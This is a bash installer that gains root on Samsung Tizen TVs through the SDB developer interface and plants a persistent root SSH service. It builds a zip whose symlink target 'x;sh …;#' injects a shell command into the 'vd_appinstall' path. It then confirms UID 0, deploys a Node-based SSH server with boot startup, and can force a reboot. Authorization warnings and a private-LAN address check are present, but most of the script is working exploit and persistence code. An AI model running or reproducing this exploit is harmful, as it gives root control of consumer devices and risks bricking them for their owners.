#!/usr/bin/env bash

# One-time installer/updater for the persistent JavaScript SSH service.
# It requires an already-authorized SDB endpoint on a TV owned by the user.

set -Eeuo pipefail
IFS=$'\n\t'

VERSION="1.0.0"
DEFAULT_SDB_PORT="26101"
SDK_INSTALLER_URL="https://download.tizen.org/sdk/Installer/tizen-sdk_10.0/web-cli_Tizen_SDK_10.0_ubuntu-64.bin"
SCRIPT_DIR="$(CDPATH= cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
PAYLOAD_DIR="$SCRIPT_DIR/tv-node-ssh"
SDB_BIN="${SDB:-}"
TV_INPUT=""
TARGET=""
SDB_HOST=""
SDB_PORT="$DEFAULT_SDB_PORT"
SERIAL=""
CONNECT_TARGET=""
ASSUME_YES=0
FORCE_KEYS=0
REBOOT_TEST=0
PROOF_ONLY=0
SSH_PORT="${SSH_PORT:-2222}"

die()
{
    printf '\nERROR: %s\n' "$*" >&2
    exit 1
}

info()
{
    printf '==> %s\n' "$*"
}

warn()
{
    printf 'WARNING: %s\n' "$*" >&2
}

confirm()
{
    local prompt="$1"
    if ((ASSUME_YES)); then
        return 0
    fi
    printf '%s [y/N]: ' "$prompt" >&2
    local answer
    IFS= read -r answer || return 1
    [[ "$answer" =~ ^[Yy]([Ee][Ss])?$ ]]
}

usage()
{
    cat <<'USAGE'
Samsung TV persistent SSH installer

Usage:
  ./install_samsungtv_tizen_ssh_server.sh [--target HOST[:PORT]] [options]

Options:
  -t, --target HOST[:PORT]  TV address. Prompts when omitted.
  -s, --sdb PATH            Samsung/Tizen sdb executable.
      --ssh-port PORT       Persistent SSH port (default: 2222).
      --force-keys          Replace this PC/TV's saved client and host keys.
      --reboot-test         Reboot and verify SSH after deployment.
      --proof-only          Test UID 0 only; do not deploy files.
  -y, --yes                 Accept prompts.
      --version             Print installer version.
  -h, --help                Show this help.

The first run creates persistent key state under:
  ~/.config/samsung-tv-sdb-root-ssh/<TV-IP>/

Subsequent runs reuse that state and update the TV-side code without replacing
the client identity unless --force-keys is supplied.

Authorized testing only. This installer executes commands as root on the TV.
USAGE
}

while (($#)); do
    case "$1" in
        -t|--target)
            (($# >= 2)) || die "$1 requires a value"
            TV_INPUT="$2"
            shift 2
            ;;
        -s|--sdb)
            (($# >= 2)) || die "$1 requires a value"
            SDB_BIN="$2"
            shift 2
            ;;
        --ssh-port)
            (($# >= 2)) || die "$1 requires a value"
            SSH_PORT="$2"
            shift 2
            ;;
        --force-keys)
            FORCE_KEYS=1
            shift
            ;;
        --reboot-test)
            REBOOT_TEST=1
            shift
            ;;
        --proof-only)
            PROOF_ONLY=1
            shift
            ;;
        -y|--yes)
            ASSUME_YES=1
            shift
            ;;
        --version)
            printf '%s\n' "$VERSION"
            exit 0
            ;;
        -h|--help)
            usage
            exit 0
            ;;
        *)
            die "Unknown option: $1"
            ;;
    esac
done

for command in bash python3 tar ssh ssh-keygen; do
    command -v "$command" >/dev/null 2>&1 ||
        die "Required host command is missing: $command"
done

[[ -d "$PAYLOAD_DIR" ]] ||
    die "Missing TV payload directory: $PAYLOAD_DIR"
[[ "$SSH_PORT" =~ ^[1-9][0-9]{0,4}$ ]] ||
    die "Invalid SSH port: $SSH_PORT"
((SSH_PORT <= 65535)) || die "SSH port is outside 1-65535."

parse_target()
{
    local value="$1"
    if [[ "$value" == *:* ]]; then
        SDB_HOST="${value%:*}"
        SDB_PORT="${value##*:}"
    else
        SDB_HOST="$value"
        SDB_PORT="$DEFAULT_SDB_PORT"
    fi

    [[ "$SDB_HOST" =~ ^([0-9]{1,3}\.){3}[0-9]{1,3}$ ]] ||
        die "Only an IPv4 TV address is supported."
    [[ "$SDB_PORT" =~ ^[1-9][0-9]{0,4}$ ]] ||
        die "Invalid SDB port: $SDB_PORT"
    ((SDB_PORT <= 65535)) || die "SDB port is outside 1-65535."

    local octet
    local first
    local second
    IFS='.' read -r first second _ _ <<< "$SDB_HOST"
    local raw_octets
    IFS='.' read -r -a raw_octets <<< "$SDB_HOST"
    for octet in "${raw_octets[@]}"; do
        ((10#$octet <= 255)) || die "Invalid IPv4 TV address: $SDB_HOST"
    done

    # The installer is intentionally restricted to private LAN TV addresses.
    local private=0
    ((10#$first == 10)) && private=1
    ((10#$first == 172 && 10#$second >= 16 &&
      10#$second <= 31)) && private=1
    ((10#$first == 192 && 10#$second == 168)) && private=1
    ((private == 1)) ||
        die "The TV must use a private LAN IPv4 address."

    TARGET="$SDB_HOST:$SDB_PORT"
    if [[ "$SDB_PORT" == "$DEFAULT_SDB_PORT" ]]; then
        CONNECT_TARGET="$SDB_HOST"
        SERIAL="$SDB_HOST:$DEFAULT_SDB_PORT"
    else
        CONNECT_TARGET="$TARGET"
        SERIAL="$TARGET"
    fi
}

find_sdb()
{
    if [[ -n "$SDB_BIN" ]]; then
        return
    fi
    if command -v sdb >/dev/null 2>&1; then
        SDB_BIN="$(command -v sdb)"
    elif [[ -x "$HOME/tizen-studio/tools/sdb" ]]; then
        SDB_BIN="$HOME/tizen-studio/tools/sdb"
    elif [[ -x "$HOME/tizen-studio/tools/sdb.exe" ]]; then
        SDB_BIN="$HOME/tizen-studio/tools/sdb.exe"
    fi
}

install_sdb()
{
    info "Official Samsung SDB was not found."
    printf 'Installer source:\n  %s\n' "$SDK_INSTALLER_URL"
    confirm "Download and install the official Tizen SDK Web CLI?" ||
        die "SDB is required. Install it, then run this script again."

    [[ "$(uname -s)" == "Linux" && "$(uname -m)" == "x86_64" ]] ||
        die "Automatic SDK installation is provided only for Linux x86_64."
    local download_tool
    if command -v curl >/dev/null 2>&1; then
        download_tool="curl"
    elif command -v wget >/dev/null 2>&1; then
        download_tool="wget"
    else
        die "curl or wget is required to download the Tizen SDK."
    fi

    local cache_dir="$HOME/.cache/samsung-tv-sdb-root-ssh"
    local installer="$cache_dir/web-cli_Tizen_SDK_10.0_ubuntu-64.bin"
    mkdir -p "$cache_dir"
    if [[ ! -x "$installer" ]]; then
        info "Downloading the official Tizen Studio installer."
        if [[ "$download_tool" == "curl" ]]; then
            curl --fail --location "$SDK_INSTALLER_URL" -o "$installer"
        else
            wget -O "$installer" "$SDK_INSTALLER_URL"
        fi
        chmod 0700 "$installer"
    fi

    info "Installing Tizen Studio Web CLI."
    "$installer" --accept-license --no-java-check "$HOME/tizen-studio"
    SDB_BIN="$HOME/tizen-studio/tools/sdb"
}

ensure_sdb()
{
    find_sdb
    if [[ -z "$SDB_BIN" || ! -x "$SDB_BIN" ]]; then
        install_sdb
    fi
    [[ -x "$SDB_BIN" ]] || die "SDB is not executable: $SDB_BIN"
    "$SDB_BIN" version >/dev/null ||
        die "The selected SDB executable could not report its version."
}

run_with_timeout()
{
    # Avoid requiring GNU timeout, so the script also works on macOS.
    local seconds="$1"
    local output="$2"
    shift 2
    : > "$output"
    "$@" >"$output" 2>&1 &
    local pid=$!
    local timed_out="$WORK_DIR/timeout-$pid"
    (
        sleep "$seconds"
        if kill -0 "$pid" 2>/dev/null; then
            : > "$timed_out"
            kill "$pid" 2>/dev/null || true
            sleep 1
            kill -9 "$pid" 2>/dev/null || true
        fi
    ) &
    local watcher=$!
    local result=0
    wait "$pid" || result=$?
    kill "$watcher" 2>/dev/null || true
    wait "$watcher" 2>/dev/null || true
    if [[ -f "$timed_out" ]]; then
        return 124
    fi
    return "$result"
}

build_zip()
{
    local zip_path="$1"
    local payload_path="$2"
    python3 - "$zip_path" "$payload_path" <<'PY'
import stat
import sys
import zipfile

archive, payload = sys.argv[1:]
with zipfile.ZipFile(archive, "w", compression=zipfile.ZIP_STORED) as output:
    regular = zipfile.ZipInfo(payload)
    regular.create_system = 3
    regular.external_attr = (stat.S_IFREG | 0o644) << 16
    output.writestr(regular, b"x\n")

    link = zipfile.ZipInfo("link")
    link.create_system = 3
    link.external_attr = (stat.S_IFLNK | 0o777) << 16
    output.writestr(link, payload.encode("utf-8"))
PY
}

run_exploit_worker()
{
    local local_worker="$1"
    local output="$2"
    local stamp="$3"
    local app_id="TVSSH${stamp}"
    local token="tvssh${stamp}"
    local remote_base="/opt/usr/apps/tmp"
    local remote_worker="$remote_base/${token}-worker.sh"
    local remote_payload="$remote_base/${token}-payload.sh"
    local remote_zip="$remote_base/${token}.zip"
    local remote_dir="$remote_base/${token}"
    local local_zip="$WORK_DIR/${token}.zip"
    local wrapper="$WORK_DIR/${token}-worker.sh"
    local payload_path="x;sh ${remote_worker};#"

    build_zip "$local_zip" "$payload_path"
    cat > "$wrapper" <<EOF
#!/bin/sh
cleanup()
{
    rm -rf '$remote_dir' '$remote_zip' '$remote_worker' '$remote_payload'
}
trap cleanup EXIT HUP INT TERM
/bin/sh '$remote_payload'
EOF
    chmod 0700 "$wrapper"
    "$SDB_BIN" -s "$SERIAL" push "$local_worker" "$remote_payload" >/dev/null
    "$SDB_BIN" -s "$SERIAL" push "$wrapper" "$remote_worker" >/dev/null
    "$SDB_BIN" -s "$SERIAL" push "$local_zip" "$remote_zip" >/dev/null
    "$SDB_BIN" -s "$SERIAL" shell 0 un_zip "$token" "$token" >"$output" 2>&1 ||
        die "Remote un_zip failed; see $output."

    local rc=0
    run_with_timeout 25 "${output}.trigger" \
        "$SDB_BIN" -s "$SERIAL" shell 0 \
        vd_appinstall "$app_id" "$remote_dir/link" || rc=$?
    cat "${output}.trigger" >>"$output"
    if ((rc != 0)); then
        die "The exploit trigger did not complete (status $rc); see $output."
    fi
    "$SDB_BIN" -s "$SERIAL" shell 0 rm -rf "$remote_dir" \
        "$remote_zip" "$remote_worker" "$remote_payload" >/dev/null 2>&1 || true
}

proof_vulnerability()
{
    local stamp
    stamp="$(python3 - <<'PY'
import secrets
print(secrets.token_hex(8))
PY
)"
    local marker="__TV_SSH_UID0_${stamp}__"
    local worker="$WORK_DIR/proof-worker.sh"
    local output="$WORK_DIR/proof.out"
    cat > "$worker" <<EOF
#!/bin/sh
printf '%s\\n' '$marker'
id 2>&1
exit 0
EOF
    chmod 0700 "$worker"

    info "Testing the documented UID 0 command-execution path."
    run_exploit_worker "$worker" "$output" "$stamp"
    cat "$output"
    grep -Fq "$marker" "$output" &&
        grep -Eq '^uid=0\(root\)' "$output" ||
        die "UID 0 was not confirmed. No deployment was performed."
    info "UID 0 execution confirmed."
}

make_keys_and_package()
{
    local state_dir="$1"
    local package="$2"
    local key_dir="$state_dir/keys"
    local client_key="$state_dir/client_key"
    local stage="$WORK_DIR/package"

    mkdir -p "$key_dir" "$stage"
    chmod 0700 "$state_dir" "$key_dir"

    if ((FORCE_KEYS)); then
        rm -f "$client_key" "$client_key.pub" \
            "$key_dir/host_key" "$key_dir/host_key.pub" \
            "$key_dir/control.token" "$state_dir/known_hosts"
    fi

    if [[ ! -f "$client_key" ]]; then
        info "Generating this PC's dedicated SSH client key."
        ssh-keygen -q -t rsa -b 3072 -m PEM -N '' \
            -C "samsung-tv-${SDB_HOST}" -f "$client_key"
    fi
    if [[ ! -f "$key_dir/host_key" ]]; then
        info "Generating the TV SSH host key."
        ssh-keygen -q -t rsa -b 3072 -m PEM -N '' \
            -C "samsung-tv-${SDB_HOST}-host" -f "$key_dir/host_key"
    fi
    if [[ ! -f "$key_dir/control.token" ]]; then
        python3 - "$key_dir/control.token" <<'PY'
import os
import secrets
import sys

path = sys.argv[1]
fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
with os.fdopen(fd, "w") as output:
    output.write(secrets.token_hex(32) + "\n")
PY
    fi

    chmod 0600 "$client_key" "$key_dir/host_key" \
        "$key_dir/control.token"
    chmod 0644 "$client_key.pub" "$key_dir/host_key.pub"

    rm -rf "$stage/ssh-node.new"
    cp -a "$PAYLOAD_DIR" "$stage/ssh-node.new"
    rm -rf "$stage/ssh-node.new/tests"
    rm -f "$stage/ssh-node.new/README.md"
    mkdir -p "$stage/ssh-node.new/keys"
    cp "$key_dir/host_key" "$stage/ssh-node.new/keys/host_key"
    cp "$key_dir/host_key.pub" \
        "$stage/ssh-node.new/keys/host_key.pub"
    cp "$client_key.pub" \
        "$stage/ssh-node.new/keys/authorized_key.pub"
    cp "$key_dir/control.token" \
        "$stage/ssh-node.new/keys/control.token"
    cat > "$stage/ssh-node.new/config.env" <<EOF
SSH_LISTEN_PORT='$SSH_PORT'
EOF

    chmod 0700 "$stage/ssh-node.new" \
        "$stage/ssh-node.new/keys" \
        "$stage/ssh-node.new/start.sh" \
        "$stage/ssh-node.new/supervisor.sh" \
        "$stage/ssh-node.new/install-startup.sh" \
        "$stage/ssh-node.new/pty-shell.py"
    chmod 0600 "$stage/ssh-node.new"/*.js \
        "$stage/ssh-node.new"/*.sh \
        "$stage/ssh-node.new/bashrc" "$stage/ssh-node.new/config.env" \
        "$stage/ssh-node.new/keys/"*
    chmod 0700 "$stage/ssh-node.new/start.sh" \
        "$stage/ssh-node.new/supervisor.sh" \
        "$stage/ssh-node.new/install-startup.sh" \
        "$stage/ssh-node.new/pty-shell.py"

    tar --owner=0 --group=0 --numeric-owner -czf "$package" \
        -C "$stage" ssh-node.new
}

deploy_package()
{
    local package="$1"
    local stamp
    stamp="$(python3 - <<'PY'
import secrets
print(secrets.token_hex(8))
PY
)"
    local remote_package="/opt/usr/apps/tmp/tvssh-${stamp}.tar.gz"
    local worker="$WORK_DIR/install-worker.sh"
    local output="$WORK_DIR/install.out"

    "$SDB_BIN" -s "$SERIAL" push "$package" "$remote_package" >/dev/null
    cat > "$worker" <<EOF
#!/bin/sh
set -eu

ARCHIVE='$remote_package'
NEW='/opt/ssh-node.new'
LIVE='/opt/ssh-node'
OLD='/opt/ssh-node.previous'
INSTALLED=0

cleanup()
{
    rm -rf "\$NEW" "\$ARCHIVE"
}

rollback()
{
    if [ "\$INSTALLED" -ne 1 ] && [ -d "\$OLD" ]; then
        rm -rf "\$LIVE"
        mv "\$OLD" "\$LIVE"
        "\$LIVE/start.sh" >/dev/null 2>&1 || true
    fi
    cleanup
}
trap rollback EXIT HUP INT TERM

rm -rf "\$NEW"
tar -xzf "\$ARCHIVE" -C /opt
[ -f "\$NEW/server.js" ]
[ -f "\$NEW/helper.js" ]
[ -f "\$NEW/pty-shell.py" ]
[ -f "\$NEW/keys/host_key" ]
[ -f "\$NEW/keys/authorized_key.pub" ]

for pid_file in "\$LIVE/tv-node-ssh.pid" "\$LIVE/tv-node-command-broker.pid"; do
    if [ -f "\$pid_file" ]; then
        pid=\$(cat "\$pid_file" 2>/dev/null || true)
        if [ -n "\$pid" ]; then
            kill "\$pid" 2>/dev/null || true
        fi
    fi
done

rm -rf "\$OLD"
if [ -d "\$LIVE" ]; then
    mv "\$LIVE" "\$OLD"
fi
mv "\$NEW" "\$LIVE"
chown -R root:root "\$LIVE"
chmod 0700 "\$LIVE" "\$LIVE/keys" "\$LIVE/start.sh" \
    "\$LIVE/supervisor.sh" "\$LIVE/install-startup.sh" \
    "\$LIVE/pty-shell.py"
chmod 0600 "\$LIVE"/*.js "\$LIVE/bashrc" "\$LIVE/keys/"*

"\$LIVE/install-startup.sh"
"\$LIVE/start.sh"
sleep 2
kill -0 "\$(cat "\$LIVE/tv-node-ssh.pid")"
kill -0 "\$(cat "\$LIVE/tv-node-command-broker.pid")"
INSTALLED=1
rm -rf "\$OLD"
trap cleanup EXIT HUP INT TERM
printf '%s\\n' '__TV_SSH_DEPLOYED_${stamp}__'
EOF
    chmod 0700 "$worker"

    info "Deploying persistent SSH files through the confirmed UID 0 path."
    run_exploit_worker "$worker" "$output" "$stamp"
    grep -Fq "__TV_SSH_DEPLOYED_${stamp}__" "$output" ||
        die "Deployment did not report completion."
}

ssh_command()
{
    local state_dir="$1"
    shift
    ssh \
        -p "$SSH_PORT" \
        -i "$state_dir/client_key" \
        -o IdentitiesOnly=yes \
        -o BatchMode=yes \
        -o UserKnownHostsFile="$state_dir/known_hosts" \
        -o StrictHostKeyChecking=accept-new \
        -o ServerAliveInterval=15 \
        -o ServerAliveCountMax=3 \
        -o ConnectTimeout=8 \
        -o KexAlgorithms=+diffie-hellman-group14-sha1 \
        -o HostkeyAlgorithms=+ssh-rsa \
        -o PubkeyAcceptedAlgorithms=+ssh-rsa \
        "root@$SDB_HOST" "$@"
}

verify_ssh()
{
    local state_dir="$1"
    local attempt
    for attempt in $(seq 1 20); do
        if ssh_command "$state_dir" \
            'printf "SSH_VERIFY_OK\n"; id; systemctl status AT-HUB.service 2>&1 | head -n 8' \
            >"$WORK_DIR/ssh-verify.out" 2>&1; then
            cat "$WORK_DIR/ssh-verify.out"
            return 0
        fi
        sleep 3
    done
    cat "$WORK_DIR/ssh-verify.out" >&2
    return 1
}

if [[ -z "$TV_INPUT" ]]; then
    printf 'TV IPv4 address (for example 192.168.1.50): ' >&2
    IFS= read -r TV_INPUT || die "Could not read the TV address."
fi
[[ -n "$TV_INPUT" ]] || die "TV address cannot be empty."
parse_target "$TV_INPUT"

cat <<'NOTICE'
======================================================================
AUTHORIZED TESTING ONLY

Before continuing:
1. The TV must be yours or you must have explicit authorization.
2. In Smart Hub > Apps, enter 12345 and enable Developer Mode.
3. Enter this computer's PRIVATE LAN IP in Developer Mode.
4. Cold-boot the TV (unplug power for at least one minute).
5. "Developer Mode" should appear in red in Apps.
6. Keep a recovery path, full backup, and official firmware information.

This installer enables a persistent root SSH service. Root shell access can
brick or irreversibly alter a television if used carelessly. Do not expose
port 2222 on a router or the public Internet.
======================================================================
NOTICE

confirm "These prerequisites are complete and testing is authorized" ||
    die "Installation cancelled."

WORK_DIR="$(mktemp -d "${TMPDIR:-/tmp}/samsung-tv-root-ssh.XXXXXX")"
cleanup()
{
    rm -rf "$WORK_DIR"
}
trap cleanup EXIT
trap 'exit 130' INT
trap 'exit 143' TERM

ensure_sdb
info "Connecting to $CONNECT_TARGET with $SDB_BIN."
"$SDB_BIN" connect "$CONNECT_TARGET" >/dev/null
STATE="$("$SDB_BIN" -s "$SERIAL" get-state 2>&1)" ||
    die "Could not query SDB target state: $STATE"
[[ "$(printf '%s\n' "$STATE" | awk 'NF {print $1; exit}')" == "device" ]] ||
    die "SDB target is not ready (state: $STATE)."

proof_vulnerability
((PROOF_ONLY == 0)) || {
    info "Proof-only mode complete; SSH was not deployed."
    exit 0
}

confirm "Deploy or update persistent SSH on $SDB_HOST port $SSH_PORT?" ||
    die "UID 0 was verified, but deployment was not requested."

SAFE_HOST="${SDB_HOST//[^A-Za-z0-9_.-]/_}"
STATE_DIR="$HOME/.config/samsung-tv-sdb-root-ssh/$SAFE_HOST"
PACKAGE="$WORK_DIR/tv-node-ssh.tar.gz"
make_keys_and_package "$STATE_DIR" "$PACKAGE"
deploy_package "$PACKAGE"
verify_ssh "$STATE_DIR" ||
    die "SSH deployment completed, but post-install verification failed."

if ((REBOOT_TEST)); then
    warn "The TV will now reboot to verify persistence."
    confirm "Reboot $SDB_HOST now?" &&
        ssh_command "$STATE_DIR" 'sync; /sbin/reboot -f' || true
    sleep 20
    verify_ssh "$STATE_DIR" ||
        die "SSH did not return after the reboot."
fi

cat <<EOF

Persistent SSH installation verified.

Private key:
  $STATE_DIR/client_key

Connect with:
  ssh -tt -p $SSH_PORT \\
    -i "$STATE_DIR/client_key" \\
    -o IdentitiesOnly=yes \\
    -o UserKnownHostsFile="$STATE_DIR/known_hosts" \\
    -o ServerAliveInterval=15 \\
    -o ServerAliveCountMax=3 \\
    -o KexAlgorithms=+diffie-hellman-group14-sha1 \\
    -o HostkeyAlgorithms=+ssh-rsa \\
    -o PubkeyAcceptedAlgorithms=+ssh-rsa \\
    root@$SDB_HOST

Keep the private key secret and keep port $SSH_PORT on the LAN only.
EOF
